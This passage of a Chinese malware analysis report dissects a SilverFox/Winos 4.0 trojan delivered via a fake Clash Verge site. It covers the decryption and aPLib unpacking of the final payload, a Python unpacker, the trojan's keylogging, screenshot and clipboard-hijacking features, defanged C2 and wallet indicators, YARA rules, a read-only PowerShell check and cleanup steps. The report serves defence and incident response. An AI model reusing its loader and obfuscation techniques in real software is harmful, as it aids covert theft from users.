1. **本地缓存路径构造（`sub_25C4`）**：调用 `SHGetFolderPathA(NULL, CSIDL_COMMON_APPDATA [35], NULL, 0, buf)` 获取 `C:\ProgramData`，依次拼接 `\` + `DMV2+0x10B`（`411A6E8B0000BCFA`）+ `\` + `'0'`（ASCII `48`），最终定位磁盘隐藏文件 **`C:\ProgramData\411A6E8B0000BCFA\0`**。
2. **内存解密与加载**：`sub_3` 预先 `VirtualAlloc(NULL, 4194318, MEM_COMMIT|MEM_RESERVE [0x3000], PAGE_EXECUTE_READWRITE [0x40])` 申请约 4 MiB 可执行缓冲区；读取本地文件后校验大小落在 `(10240, 0x400000]` 区间，调用 `sub_8B2(buf, size, cfg + 267)` 以 `411A6E8B0000BCFA` 为循环密钥逐字节异或，再移交 `sub_2CA2` 完成解压与内存加载。
3. **C2 回连兜底**：若本地缓存文件不存在或校验失败，则调用 `ws2_32!WSAStartup(0x0202, &wsaData)` 并进入 `while (!sub_2EE5(&ctx));` 循环，从 `35.71.177[.]164` 拉取下一阶段载荷。

---

### Stage 6–7：隐藏载荷解密、`aPLib` 比特流验证与最终远控剖析

在宿主机检查 `C:\ProgramData\411A6E8B0000BCFA\0` 确认为 **217,412 字节**的加密二进制文件。按 `sub_8B2` 算法以 `b"411A6E8B0000BCFA"` 循环异或后，前 16 字节如下：

```text
4D 38 5A 90 38 03 66 02 04 09 71 FF 81 B8 C2 91
```

#### 6.1 `aPLib` 压缩格式逐位静态识别
表面看似乎是受损的 PE 头（`4D` 后插了 `38` 再出现 `5A 90`），但逐位解析即可 100% 实锤为无封装头的原始 **`aPLib`**（LZ77 变种）压缩流：

- **初始字面量**：`aPLib` 规范固定将字节 `0x00` 原样输出 → **`4D`** (`'M'`)；
- **加载 Tag 字节 `@0x01 = 0x38`（`00111000b`）**：
    - `bit 7 = 0` → 字面量 **`5A`** (`'Z'`)；
    - `bit 6 = 0` → 字面量 **`90`**；
    - `bits 5..3 = 111` + 4 位偏移（`000` 接下一 Tag `@0x04 = 0x38` 的 `bit 7 = 0`，即 `offs = 0`）→ 输出零字节 **`00`**；
- **Tag `@0x04 = 0x38` 剩余位**：
    - `bit 6 = 0` → 字面量 **`03`**；
    - `bits 5..3 = 111` + 4 位偏移 `0000`（接 Tag `@0x06 = 0x66` 的 `bit 7 = 0`）→ 输出 **`00`**；
- **Tag `@0x06 = 0x66`（`01100110b`）**：
    - `bits 6..4 = 110` + 字节 `0x02`（`offs = 1, len = 2`）→ 拷贝前 1 字节 2 次 → **`00 00`**；
    - `bit 3 = 0` → 字面量 **`04`**；
    - `bits 2..0 = 110` + 字节 `0x09`（`offs = 4, len = 3`）→ 拷贝 **`00 00 00`**；
- 最终流式还原出 **`4D 5A 90 00 03 00 00 00 04 00 00 00 FF FF 00 00`**——标准 Windows PE DOS 头部。

#### 6.2 可复现的纯 Python `DMV2` + `aPLib` 脱壳脚本

```python
import hashlib, struct

def decrypt_dmv2(stage5: bytes) -> tuple[bytes, str, bytes]:
    idx = stage5.find(b"%@)!#!$")
    cfg = bytearray(stage5[idx + 7 : idx + 7 + 464])
    M = 0xFFFFFFFF
    seed = 0xC0DEFACE
    for i in range(len(cfg)):
        x = (seed + 0x9E3779B9 * i) & M
        x = ((x ^ (x >> 16)) * 0x7FEB352D) & M
        x = ((x ^ (x >> 15)) * 0x846CA68B) & M
        cfg[i] ^= (x ^ (x >> 16)) & 0xFF
    assert cfg[:4] == b"DMV2"
    c2_ip = bytes(cfg[12:]).split(b"\x00", 1)[0].decode()
    key = bytes(cfg[267:297]).split(b"\x00", 1)[0]
    return bytes(cfg), c2_ip, key

def aplib_decompress(src: bytes) -> bytes:
    out, i, tag, bc, r0, lwm = bytearray([src[0]]), 1, 0, 0, -1, 0
    def gb():
        nonlocal i, tag, bc
        if bc == 0: tag, i, bc = src[i], i + 1, 8
        bc -= 1
        return (tag >> bc) & 1
    def gg():
        v = 1
        while True:
            v = (v << 1) | gb()
            if not gb(): return v
    while i < len(src):
        if gb():
            if gb():
                if gb():
                    offs = (gb() << 3) | (gb() << 2) | (gb() << 1) | gb()
                    out.append(out[-offs] if offs else 0); lwm = 0
                else:
                    b = src[i]; i += 1
                    offs = b >> 1
                    if offs == 0: break
                    for _ in range(2 + (b & 1)): out.append(out[-offs])
                    r0, lwm = offs, 1
            else:
                offs = gg()
                if lwm == 0 and offs == 2:
                    for _ in range(gg()): out.append(out[-r0])
                else:
                    offs = (offs - (2 if lwm else 3)) * 256 + src[i]; i += 1
                    length = gg() + (offs >= 32000) + (offs >= 1280) + (2 if offs < 128 else 0)
                    for _ in range(length): out.append(out[-offs])
                    r0 = offs
                lwm = 1
        else:
            out.append(src[i]); i += 1; lwm = 0
    return bytes(out)

# 对 C:\ProgramData\411A6E8B0000BCFA\0 解密+解压
# raw = open("programdata_0.enc", "rb").read()
# dec = bytes(b ^ key[idx % len(key)] for idx, b in enumerate(raw))
# pe  = aplib_decompress(dec)  # 388,096 B, SHA256=90EA41E3C82116897B3BFF9B9FC2C8BD5ACDBE2DAD533E6D63746D19B928B34E
```

#### 6.3 最终 PE 能力定性与家族特征确认

1. **反病毒交叉印证**：在宿主机 NTFS 路径写入解压后的 `388,096 B`（379.0 KB）PE 瞬间，Windows Defender 实时监控立刻锁定隔离并报毒 **`Trojan:Win32/NetLoader.SK!MTB`**（前期样本另有关联检出 `Trojan:Win32/Suschil!rfn`）。这从侧面证明：攻击者耗费 6 层混淆与无文件注册表嵌套，核心目的就是将这款已被主流杀软收录特征的 Winos 4.0 核心 PE 长期隐藏在内存中，实现长达 140 天的零告警驻留。
2. **核心功能模块**：脱壳 PE 内部明文字符串涵盖 `OpenClipboard`、`SetClipboardData`、`KEYLOG`、`SCREENSHOT`/`ScreenShot`、`Chrome`、`Edge`、`Firefox`、`cmd.exe`、`InternetOpen` 以及内网开发遗留地址特征 `192.168.1.115`。
3. **银狐 / Winos 4.0 典型目录指纹**：四个隐藏目录呈现高度一致的命名规律 **`<8位十六进制>0000<4位十六进制>`**（如 `411A6E8B0000BCFA`、`670C94B700006A05`、`5CF0379E00002140`、`5A250A620000DB7B`，第 9–12 字符固定为 `0000`），目录内统一包含 `0`（x86 主载荷）或 `1`（x64 主载荷）、`Modules\x64\index.dat` + `*.bin` 插件槽位、`BCLIPBOARD`/`ACLIPBOARD`（剪贴板劫持规则）、`AFILTER`（自动化目标筛选规则，Gen 4 中扩充至 17,640 B）、`LOGIN_OVERRIDE`、`GROUP`、`REMARK` 与 `INSTALL_TIME`——为典型的银狐 / Winos 4.0 模块化灰产远控架构。

---

## 四、MITRE ATT&CK 映射

| 战术（Tactic） | 技术编号 | 技术名称 | 本案实证 |
| :--- | :--- | :--- | :--- |
| Initial Access | T1189 / T1608.006 | Drive-by Compromise / SEO Poisoning | Bing 中文搜索 `clash` 命中钓鱼站 `clash-verge[.]co`，跳转 `dy.asfsafffsa[.]xyz` 分发载荷 |
| Execution | T1204.002 | Malicious File | 无签名 Inno Setup 捆绑包同时部署可正常运行的 Clash Verge v2.5.2 |
| Persistence | T1037.001 | Boot or Logon Initialization Scripts: Logon Script | 劫持 `HKCU\Environment\UserInitMprLogonScript` 并结合 `conhost --headless` |
| Defense Evasion | T1574.002 | Hijack Execution Flow: DLL Side-Loading | `update-driver.exe` 侧加载现场拼接的 `UpdateDriverSdk.dll` |
| Defense Evasion | T1055 / T1574 | EntryPoint Overwrite (In-Memory OEP Hijack) | `DllMain` 经 `WriteProcessMemory` 覆写宿主自身 OEP（550 B），规避 Loader Lock |
| Defense Evasion | T1027 / T1140 | Obfuscated Files or Information / Deobfuscate | UTF-16LE 混淆 `repair.bat`、PE 头拆分、`XOR 0x4F`、两轮 `SGN` 多态壳、`eb 05` 花指令、栈字符串、`aPLib` |
| Defense Evasion | T1112 | Modify Registry（Fileless Storage） | 将 13,871 B 加密多态 Shellcode 隐藏于 `HKCU\Console\Channel` |
| Collection | T1115 / T1056.001 / T1113 | Clipboard Data / Keylogging / Screen Capture | 剪贴板 TRON 地址实时篡改，内置 `KEYLOG`、`SCREENSHOT` 及三浏览器窃密目标 |
| Command and Control | T1071 / T1105 | Application Layer Protocol / Ingress Tool Transfer | 回连 `35.71.177[.]164`，140 天内迭代下发 3 代 x64 加载器与 `71347E41.bin` 模块 |

---

## 五、全链路 IOC 清单（已脱敏）

### 5.1 网络与钱包 IOC

| 类型 | 值 | 角色与备注 |
| :--- | :--- | :--- |
| 钓鱼落地页 | `hxxps://clash-verge[.]co/` | Bing 中文搜索 `clash` SEO 投毒仿冒官网 |
| 载荷分发 URL | `hxxps://dy.asfsafffsa[.]xyz/p7/Clash-X64.zip` | 一次性随机载荷分发域名 |
| 初始载荷文件名 | `Clash-X64.zip` | 内含无签名 `Clash version 2.5.2.0` Inno Setup 安装器 |
| C2 服务器 IP | `35.71.177[.]164` | Stage 5 `DMV2`（`+0x00C`）明文回连地址 |
| 攻击者钱包（TRON） | `TNuw64LCEWKSKS58Cvx3CUtGoCYaoknXC8` | 剪贴板 TRC-20 地址劫持目标（Base58Check 合法） |

### 5.2 主机持久化与文件系统特征

| 类型 | 路径 / 键名 | 说明 |
| :--- | :--- | :--- |
| 注册表持久化 | `HKCU\Environment\UserInitMprLogonScript` | 启动 `WinConnectHealthScanner.exe` 与 `conhost --headless WinCoreWorkerHealthlts.exe` |
| 注册表无文件载荷 | `HKCU\Console\Channel` | `REG_BINARY`，13,871 B（`XOR 0x4F` + 两轮 SGN） |
| 假安装目录 | `C:\Program Files (x86)\Clash\` | 无签名 `clash-verge.exe` v2.5.2 + `unins000.exe` |
| 恶意组件目录 | `%LOCALAPPDATA%\Chatwork\` | 白加黑组件、看门狗与多代演进加载器 |
| 部署完成标记 | `%LOCALAPPDATA%\update.log` | 2 字节明文 `OK` |
| 隐藏模块目录 | `C:\ProgramData\{411A6E8B0000BCFA, 670C94B700006A05, 5CF0379E00002140, 5A250A620000DB7B}\` | 命名规律 `^[0-9A-Fa-f]{8}0000[0-9A-Fa-f]{4}$`，同时充当主载荷循环 XOR 密钥 |

### 5.3 样本文件 SHA-256 汇总

| 阶段 / 文件名 | 字节大小 | SHA-256 | 角色 |
| :--- | ---: | :--- | :--- |
| `update-driver.exe` | 1,176,440 | `84763C62B87FE428C484ECA33DCA4D8E4C22C012FC2085B3EE859349D6CC3DDD` | 侧加载白利用宿主 |
| `UpdateDriverSdk.dll` | 88,576 | `F2EF8DE4965C9BF193AD2F9DBFF40E1922582C6CFB73EA7A14BF299F79BD325E` | 侧加载恶意 DLL（FNV-1a + 550 B OEP 覆写） |
| `package` | 2 | `9B8DB510EF42B8ED54A3712636FDA55A4F8CFCD5493E20B74AB00CD4F3979F2D` | 拆分 PE 头（`4D 5A`） |
| `fixpp` | 88,574 | `A776596B9EAFD6E3FA30A81730B2EB3EBF1AE99A06544493F18608E2DF668585` | 拆分 DLL 主体 |
| `repair.bat` | 368 | `E2BE42D7816798512C0E36592E58119834477319F5E47B66C04B56C3D46D48BE` | UTF-16LE 混淆拼包与 10s 看门狗 |
| `config.vbe` | 202 | `E08827BA9F0D5B8EE05BCBFEEF89DA6A049B2A8079283DA04739E2CDC8BF3FA6` | Script Encoder 编码隐藏启动脚本 |
| `WinConnectHealthScanner.exe` | 1,971,322 | `E9681FD7BCEC13885A50369753C53D9D2FBB3A9F00B9D24DAD03301F5DABB726` | Gen 2 演进加载器（2026-10-09，命中 Triage） |
| `WinNetHealth.exe` | 1,751,121 | `A0ED8045BB52DD0838AD679672426462C54C2B7E6C025F191F8F7AAABA357EE0` | Gen 3 演进加载器（2026-10-21） |
| `WinCoreWorkerHealthlts.exe` | 2,411,520 | `CDFC7441998E9DC4E9F634ABC979CECBCA36FE0A324E518E0BD4C9DA0226B057` | Gen 4 演进加载器（2026-12-10） |
| **Stage 7 脱壳核心 PE** | **388,096** | **`90EA41E3C82116897B3BFF9B9FC2C8BD5ACDBE2DAD533E6D63746D19B928B34E`** | `411A6E8B0000BCFA\0` 异或+aPLib 解压后的银狐 / Winos 4.0 核心 PE |

---

## 六、检测规则与应急响应指南

### 6.1 YARA 检测规则

```yara
rule SilverFox_Winos4_UpdateDriverSdk_OEP_Loader {
    meta:
        description = "Detects SilverFox/Winos 4.0 side-loaded DLL using FNV-1a API hash and OEP overwrite to load HKCU\\Console\\Channel"
        date = "2026-12-20"
        family = "SilverFox / Winos 4.0"
    strings:
        $fnv_k32      = { C3 F6 E6 A3 } // kernel32.dll FNV-1a (-1545144637)
        $fnv_getproc  = { 25 57 F4 F8 } // GetProcAddress FNV-1a (-118204635)
        $str_wpm      = "WriteProcessMemory" ascii
        $str_reg_key  = "Console" ascii
        $str_reg_val  = "Channel" ascii
        $xor_4f       = { 80 ?? ?? 4F }
    condition:
        uint16(0) == 0x5A4D and
        $fnv_k32 and $fnv_getproc and $str_wpm and ($str_reg_key and $str_reg_val or $xor_4f)
}

rule SilverFox_Winos4_DMV2_PIC_Stager {
    meta:
        description = "Detects unpacked Stage 5 SilverFox/Winos 4.0 32-bit PIC stager with DMV2 config and lowbias32 keystream"
        date = "2026-12-20"
        family = "SilverFox / Winos 4.0"
    strings:
        $marker       = "%@)!#!$" ascii
        $magic_dmv2   = "DMV2" ascii
        $seed         = { CE FA DE C0 } // 0xC0DEFACE
        $lowbias_m1   = { 2D 35 EB 7F } // 0x7FEB352D
        $lowbias_m2   = { 8B A6 6C 84 } // 0x846CA68B
    condition:
        ($marker and $seed and $lowbias_m1 and $lowbias_m2) or ($marker and $magic_dmv2 and $lowbias_m1)
}
```

### 6.2 PowerShell 一键只读自查脚本

曾通过中文搜索引擎下载 Clash Verge 或同类代理客户端的用户，可运行以下只读命令快速排查：

```powershell
"=== 1. 检查登录脚本持久化 (UserInitMprLogonScript) ==="
(Get-ItemProperty "HKCU:\Environment" -ErrorAction SilentlyContinue).UserInitMprLogonScript

"=== 2. 检查注册表无文件载荷 (HKCU:\Console\Channel) ==="
$ch = (Get-ItemProperty "HKCU:\Console" -Name "Channel" -ErrorAction SilentlyContinue).Channel
if ($ch) { "警告! 发现 HKCU:\Console\Channel，长度: $($ch.Length) 字节" } else { "正常 (未发现)" }

"=== 3. 检查恶意释放目录与 ProgramData 特征隐藏目录 ==="
"Chatwork 目录存在: " + (Test-Path "$env:LOCALAPPDATA\Chatwork")
Get-ChildItem "C:\ProgramData" -Directory -Force -ErrorAction SilentlyContinue |
  Where-Object { $_.Name -match '^[0-9A-Fa-f]{8}0000[0-9A-Fa-f]{4}$|^[0-9A-Fa-f]{12,}$' } |
  Select-Object FullName, CreationTime | Format-Table -AutoSize

"=== 4. 检查假 Clash 安装特征 (无签名或位于 Program Files (x86)\Clash) ==="
if (Test-Path "C:\Program Files (x86)\Clash\clash-verge.exe") {
  Get-AuthenticodeSignature "C:\Program Files (x86)\Clash\clash-verge.exe" | Select-Object Status, Path
}

"=== 5. 动态剪贴板劫持探针 ==="
$probe = 'T' + ('1' * 33)
Set-Clipboard $probe; Start-Sleep -Milliseconds 1000
$after = Get-Clipboard
if ($after -ne $probe) { "警告! 剪贴板在 1 秒内被劫持为: $after" } else { "剪贴板测试正常" }

"=== 6. 检查已知 C2 活跃外连 ==="
netstat -ano | Select-String "35\.71\.177\.164"
```

### 6.3 应急处置与灾后加固建议

!!! danger "注意"
    该木马不仅实施加密货币剪贴板劫持，还集成 **`KEYLOG`、`SCREENSHOT`、浏览器数据窃取、命令行远控与 64 位动态插件框架**。仅删除落地文件无法撤销历史潜伏期内已发生的凭据外泄风险。

1. **严格按顺序终止进程**：必须**先终止看门狗 `cmd.exe`（`repair.bat`）**，再终止 `update-driver.exe` 及所有 `%LOCALAPPDATA%\Chatwork\` 下 `Win*.exe` 进程，防止 10 秒看门狗自动复活。
2. **清理驻留项与关联目录**：
    - 删除注册表键值 `HKCU\Environment\UserInitMprLogonScript` 与 `HKCU\Console\Channel`；
    - 删除 `%LOCALAPPDATA%\Chatwork\`、`%LOCALAPPDATA%\update.log` 及 `C:\ProgramData\` 下所有 `<8-hex>0000<4-hex>` 隐藏目录；
    - 彻底移除 `C:\Program Files (x86)\Clash\`，仅通过官方 [github.com/clash-verge-rev/clash-verge-rev/releases](https://github.com/clash-verge-rev/clash-verge-rev/releases) 下载正版并校验 SHA-256。
3. **凭据轮换与系统重装**：
    - 在可信干净设备上全面更换潜伏期内使用过的高价值账号密码（邮箱、GitHub、云平台 AK/SK、SSH 私钥、交易所账号、浏览器托管密码及代理订阅链接），吊销旧的浏览器会话与 API Token，并启用硬件/TOTP 2FA；
    - 对于潜伏数月且已下发未知 64 位模块（如 `71347E41.bin`）的终端，**强烈建议备份纯数据文件后格式化重装操作系统**，以获得最高等级的洁净保证。
